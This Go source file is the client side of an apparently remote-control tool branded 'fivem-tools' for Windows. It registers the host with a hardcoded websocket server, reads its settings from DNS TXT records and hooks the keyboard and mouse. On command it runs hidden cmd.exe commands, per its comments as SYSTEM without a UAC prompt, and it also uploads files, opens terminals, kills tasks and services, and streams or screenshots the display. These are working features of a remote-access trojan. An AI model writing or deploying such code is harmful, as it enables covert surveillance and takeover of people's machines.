package main

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"image"
	"log/slog"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"

	"github.com/gorilla/websocket"
	"github.com/kbinani/screenshot"
	"github.com/moutend/go-hook/pkg/keyboard"
	"github.com/moutend/go-hook/pkg/mouse"
	"github.com/moutend/go-hook/pkg/types"
	"github.com/willywotz/fivem/internal/backoff"
	"github.com/willywotz/fivem/internal/filetransfer"
	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/svc"
)

var (
	lastActivityTime time.Time
	lastActivityMu   sync.Mutex
)

type Status struct {
	MachineID string `json:"machine_id"`
	Hostname  string `json:"hostname"`
	Username  string `json:"username"`
	IP        string `json:"ip"`
	Country   string `json:"country"`
	From      string `json:"from"`
	Status    string `json:"status"`
	Version   string `json:"version"`
}

type UpdateClientStatusCommand struct {
	From       string
	SinceInput time.Duration
}

func UpdateClientStatus(cmd *UpdateClientStatusCommand) {
	slog.Info("updating client status")

	machineID, _ := machineID()
	hostname, _ := os.Hostname()
	username, _ := os.LookupEnv("USERNAME")

	ip := "unknown"
	country := "unknown"
	// ipResp, err := http.Get("https://api.country.is/")
	// if err != nil {
	// 	fmt.Fprintf(os.Stderr, "failed to get public IP: %v\n", err)
	// }
	// defer func() { _ = ipResp.Body.Close() }()
	// if ipResp.StatusCode == http.StatusOK {
	// 	var ipData struct {
	// 		IP      string `json:"ip"`
	// 		Country string `json:"country"`
	// 	}
	// 	if err := json.NewDecoder(ipResp.Body).Decode(&ipData); err != nil {
	// 		fmt.Fprintf(os.Stderr, "failed to decode IP response: %v\n", err)
	// 	} else {
	// 		ip = ipData.IP
	// 		country = ipData.Country
	// 	}
	// }

	status := "active"
	lastActivityMu.Lock()
	if time.Since(lastActivityTime) > cmd.SinceInput {
		status = "away"
	}
	lastActivityMu.Unlock()

	data := Status{
		MachineID: machineID,
		Hostname:  hostname,
		Username:  username,
		IP:        ip,
		Country:   country,
		From:      cmd.From,
		Status:    status,
		Version:   version,
	}

	body := bytes.NewBuffer(nil)
	if err := json.NewEncoder(body).Encode(data); err != nil {
		slog.Error("failed to encode status data", "err", err)
		return
	}

	baseURL := GetTxt("base_url", "http://localhost:8080")
	r, err := http.NewRequest(http.MethodPost, baseURL+"/status", body)
	if err != nil {
		slog.Error("failed to create request", "err", err)
		return
	}

	r.Header.Set("Content-Type", "application/json")
	r.Header.Set("User-Agent", "fivem-tools-client")
	r.Header.Set("Client-Hostname", hostname)

	resp, err := http.DefaultClient.Do(r)
	if err != nil {
		slog.Error("failed to post status", "err", err)
		return
	}
	defer func() { _ = resp.Body.Close() }()
	if resp.StatusCode != http.StatusCreated {
		slog.Error("post status returned error status", "code", resp.StatusCode)
		return
	}
}

type wsRequest struct {
	Action         string          `json:"action"`
	Command        string          `json:"command"`
	ShotID         string          `json:"shot_id"`
	MergeID        string          `json:"merge_id"`
	SDP            string          `json:"sdp"`
	Candidate      json.RawMessage `json:"candidate"`
	MaxSide        int             `json:"max_side"`
	Quality        int             `json:"quality"`
	TransferID     string          `json:"transfer_id"`
	Name           string          `json:"name"`
	Path           string          `json:"path"`
	Size           int64           `json:"size"`
	Offset         int64           `json:"offset"`
	Data           string          `json:"data"`
	RequestID      string          `json:"request_id"`
	SessionID      string          `json:"session_id"`
	StreamID       string          `json:"stream_id"`
	DisplayIndices []int           `json:"display_indices,omitempty"`
	FPS            int             `json:"fps"`
	Shell          string          `json:"shell"`
	Op             string          `json:"op"`
	PID            int             `json:"pid"`
}

func handleWebsocket(from string) {
	const maxBackoff = 30 * time.Second
	var delay time.Duration
	for {
		if err := runWebsocketSession(from, func() { delay = 0 }); err != nil {
			slog.Error("websocket session ended", "err", err)
		}
		delay = backoff.Next(delay, maxBackoff)
		time.Sleep(delay)
	}
}

func runWebsocketSession(from string, onRegistered func()) (retErr error) {
	defer func() {
		if r := recover(); r != nil {
			slog.Error("websocket handler panicked", "recover", r)
			retErr = fmt.Errorf("panic: %v", r)
		}
	}()

	u := url.URL{Scheme: "wss", Host: "fivem-tools.willywotz.com", Path: "/ws"}
	slog.Info("connecting", "url", u.String())

	dialer := &websocket.Dialer{
		Proxy:            http.ProxyFromEnvironment,
		HandshakeTimeout: 45 * time.Second,
	}

	conn, _, err := dialer.Dial(u.String(), nil)
	if err != nil {
		return fmt.Errorf("failed to connect to WebSocket: %w", err)
	}
	defer func() { _ = conn.Close() }()

	var writeMu sync.Mutex
	sendJSON := func(v any) error {
		writeMu.Lock()
		defer writeMu.Unlock()
		return conn.WriteJSON(v)
	}
	sendBinary := func(p []byte) error {
		writeMu.Lock()
		defer writeMu.Unlock()
		return conn.WriteMessage(websocket.BinaryMessage, p)
	}

	conn.SetPingHandler(func(appData string) error {
		writeMu.Lock()
		defer writeMu.Unlock()
		return conn.WriteMessage(websocket.PongMessage, []byte(appData))
	})

	localMachineID, _ := machineID()
	localHostname, _ := os.Hostname()
	localUsername, _ := os.LookupEnv("USERNAME")

	if err := sendJSON(map[string]string{
		"action":     "register",
		"machine_id": localMachineID,
		"hostname":   localHostname,
		"username":   localUsername,
		"from":       from,
	}); err != nil {
		return fmt.Errorf("failed to register machine: %w", err)
	}
	if onRegistered != nil {
		onRegistered()
	}
	slog.Info("registered machine", "machine_id", localMachineID, "hostname", localHostname, "username", localUsername)

	shotP2P := newShotP2PManager(sendJSON, localMachineID, localHostname, localUsername)
	defer shotP2P.closeAll()
	inService, _ := svc.IsWindowsService()
	streamMgr := newStreamManager(sendJSON, sendBinary, inService)
	defer streamMgr.Close()

	fileWriters := filetransfer.NewWriter(defaultFileDir())
	defer fileWriters.CloseAll()

	termMgr := newToolTerminal(sendJSON, localMachineID)
	defer termMgr.CloseAll()

	for {
		messageType, p, err := conn.ReadMessage()
		if err != nil {
			return fmt.Errorf("failed to read message from WebSocket: %w", err)
		}

		if messageType != websocket.TextMessage || len(p) == 0 {
			continue
		}
		if len(p) >= 15 && string(p[:15]) == "take_screenshot" {
			shotID := shotIDFromCommand(p)
			if shotID == "" {
				shotID = newShotID()
			}
			opts := shotOptionsFromCommand(p)
			slog.Info("taking screenshot", "shot_id", shotID, "max_side", opts.MaxSide, "quality", opts.Quality)
			go func(shotID string, opts ShotOptions) {
				results, err := CaptureScreenshotWithOptions(opts)
				if err != nil {
					slog.Error("failed to capture screenshot", "err", err)
				}
				sendShotResults(sendBinary, shotID, localMachineID, localHostname, localUsername, results, err)
			}(shotID, opts)
			continue
		}

		var req wsRequest
		if json.Unmarshal(p, &req) != nil {
			continue
		}
		switch req.Action {
		case "shell":
			if strings.TrimSpace(req.Command) != "" {
				go func(command string) {
					result := runShellCommand(localMachineID, command)
					if err := sendJSON(result); err != nil {
						slog.Error("failed to send shell results", "err", err)
					}
				}(req.Command)
			}
		case "file_begin", "file_chunk", "file_end":
			handleFileTool(fileWriters, sendJSON, localMachineID, req)
		case "term_open", "term_input", "term_close":
			handleTerminalTool(termMgr, sendJSON, localMachineID, req)
		case "task_list", "task_kill", "service_list", "service_action":
			handleTaskTool(sendJSON, localMachineID, req)
		case "stream_start":
			streamMgr.Start(req)
		case "stream_update":
			streamMgr.Update(req)
		case "stream_stop":
			streamMgr.Stop(req.StreamID)
		default:
			if strings.HasPrefix(req.Action, "shot_") {
				shotP2P.handle(req.Action, req.ShotID, req.MergeID, req.SDP, req.Candidate, ShotOptions{
					MaxSide: req.MaxSide,
					Quality: req.Quality,
				})
			}
		}
	}
}

// defaultFileDir puts uploaded files in Public Downloads so interactive users can find them.
func defaultFileDir() string {
	if pub := strings.TrimSpace(os.Getenv("PUBLIC")); pub != "" {
		return filepath.Join(pub, "Downloads")
	}
	return os.TempDir()
}

const maxShellOutputBytes = 64 * 1024

type shellResult struct {
	Action    string `json:"action"`
	MachineID string `json:"machine_id"`
	Command   string `json:"command"`
	Output    string `json:"output"`
	ExitCode  int    `json:"exit_code"`
	Error     string `json:"error,omitempty"`
}

type limitedBuffer struct {
	buf bytes.Buffer
	max int
}

func (b *limitedBuffer) Write(p []byte) (int, error) {
	left := b.max - b.buf.Len()
	if left > 0 {
		if len(p) > left {
			_, _ = b.buf.Write(p[:left])
		} else {
			_, _ = b.buf.Write(p)
		}
	}
	return len(p), nil
}

// runShellCommand executes in the service account (SYSTEM), so commands have
// administrator rights without a UAC prompt.
func runShellCommand(machineID, command string) shellResult {
	res := shellResult{Action: "shell_result", MachineID: machineID, Command: command}
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, "cmd.exe", "/C", command)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: windows.CREATE_NO_WINDOW}
	out := &limitedBuffer{max: maxShellOutputBytes}
	cmd.Stdout = out
	cmd.Stderr = out
	err := cmd.Run()
	res.Output = out.buf.String()
	if ctx.Err() == context.DeadlineExceeded {
		res.Error = "command timed out"
	}
	if err != nil {
		if exitErr, ok := err.(*exec.ExitError); ok {
			res.ExitCode = exitErr.ExitCode()
		} else if res.Error == "" {
			res.Error = err.Error()
		}
	}
	return res
}

func handleUpdateClientStatus(from string) {
	if localDebug {
		return
	}

	lastActivityMu.Lock()
	lastActivityTime = time.Now()
	lastActivityMu.Unlock()

	keyboardChan := make(chan types.KeyboardEvent, 100)
	_ = keyboard.Install(nil, keyboardChan)
	defer func() { _ = keyboard.Uninstall() }()

	mouseChan := make(chan types.MouseEvent, 100)
	_ = mouse.Install(nil, mouseChan)
	defer func() { _ = mouse.Uninstall() }()

	timeChan := make(chan time.Time, 1)

	go func() {
		for {
			select {
			case <-keyboardChan:
				select {
				case timeChan <- time.Now():
				default:
				}
			case <-mouseChan:
				select {
				case timeChan <- time.Now():
				default:
				}
			}
		}
	}()

	go func() {
		for t := range timeChan {
			lastActivityMu.Lock()
			lastActivityTime = t
			lastActivityMu.Unlock()
			time.Sleep(1 * time.Second)
		}
	}()

	for {
		statusTickStr := GetTxt("status_tick", "300")
		statusTickInt, _ := strconv.Atoi(statusTickStr)
		statusTick := time.Duration(statusTickInt) * time.Second

		if statusTick <= 0 {
			statusTick = 300 * time.Second // Default to 5 minutes if invalid
		}
		UpdateClientStatus(&UpdateClientStatusCommand{
			From:       from,
			SinceInput: statusTick,
		})

		time.Sleep(statusTick)
	}
}

var (
	mapTxts     map[string]string
	mapTxtsMu   sync.Mutex
	mapTxtsTime time.Time
)

func GetTxt(name string, defaultValue ...string) string {
	mapTxtsMu.Lock()
	defer mapTxtsMu.Unlock()

	ttl := time.Since(mapTxtsTime) < 5*time.Minute
	if v, ok := mapTxts[name]; ok && ttl {
		return v
	}

	localMapTxts := make(map[string]string)
	txts, err := net.LookupTXT("_fivem_tools.willywotz.com")
	if err != nil {
		slog.Error("failed to lookup TXT records", "err", err)
		return getOrDefaultMap(localMapTxts, name, defaultValue...)
	}

	for _, txt := range txts {
		for _, part := range strings.Split(txt, ";") {
			kv := strings.SplitN(part, "=", 2)
			if len(kv) != 2 {
				continue
			}
			localMapTxts[strings.TrimSpace(kv[0])] = strings.TrimSpace(kv[1])
		}
	}

	if len(localMapTxts) == 0 {
		slog.Error("no valid TXT records found")
		return getOrDefaultMap(localMapTxts, name, defaultValue...)
	}

	mapTxts = localMapTxts
	mapTxtsTime = time.Now()

	return getOrDefaultMap(localMapTxts, name, defaultValue...)
}

func getOrDefaultMap[T any](m map[string]T, key string, defaultValue ...T) T {
	if value, ok := m[key]; ok {
		return value
	}
	if len(defaultValue) > 0 {
		return defaultValue[0]
	}
	var zeroValue T
	return zeroValue
}

type CaptureScreenshotItem struct {
	DisplayIndex  int             `json:"display_index"`
	DisplayBounds image.Rectangle `json:"display_bounds"`
	Width         int             `json:"width,omitempty"`
	Height        int             `json:"height,omitempty"`
	Image         []byte          `json:"image,omitempty"`
	Error         string          `json:"error,omitempty"`
}

func CaptureScreenshot() ([]*CaptureScreenshotItem, error) {
	return CaptureScreenshotWithOptions(defaultShotOptions())
}

func CaptureScreenshotWithOptions(opts ShotOptions) (results []*CaptureScreenshotItem, err error) {
	opts = normalizeShotOptions(opts)
	results = make([]*CaptureScreenshotItem, 0)

	defer func() {
		if r := recover(); r != nil {
			err = fmt.Errorf("CaptureScreenshot panicked: %v", r)
			slog.Error("CaptureScreenshot panicked", "recover", r)
		}
	}()

	if inService, _ := svc.IsWindowsService(); inService {
		commandLine, _ := os.Executable()
		commandLine = fmt.Sprintf("%s -screenshot max_side=%d quality=%d", commandLine, opts.MaxSide, opts.Quality)

		output, err := runInUserSession(commandLine)
		if err != nil {
			err = fmt.Errorf("failed to run command in user session: %v", err)
			return results, err
		}

		name := strings.TrimPrefix(output, "screenshot:")
		name = strings.TrimSpace(name)
		if name == "" {
			err = fmt.Errorf("no screenshot file name provided")
			return results, err
		}
		file, err := os.Open(name)
		if err != nil {
			err = fmt.Errorf("failed to open screenshot file: %v", err)
			return results, err
		}

		if err := json.NewDecoder(file).Decode(&results); err != nil {
			err = fmt.Errorf("failed to decode screenshot results: %v", err)
			return results, err
		}

		_ = file.Close()
		_ = os.Remove(name)

		return results, nil
	}

	n := screenshot.NumActiveDisplays()

	for i := 0; i < n; i++ {
		r := &CaptureScreenshotItem{
			DisplayIndex:  i,
			DisplayBounds: screenshot.GetDisplayBounds(i),
		}

		img, err := screenshot.CaptureRect(r.DisplayBounds)
		if err != nil {
			r.Error = fmt.Sprintf("failed to capture screenshot: %v", err)
			results = append(results, r)
			continue
		}

		data, w, h, err := encodeScreenshotWithOptions(img, opts)
		if err != nil {
			r.Error = fmt.Sprintf("failed to encode screenshot: %v", err)
			results = append(results, r)
			continue
		}
		r.Width, r.Height = w, h
		r.Image = data
		results = append(results, r)
	}

	return results, nil
}
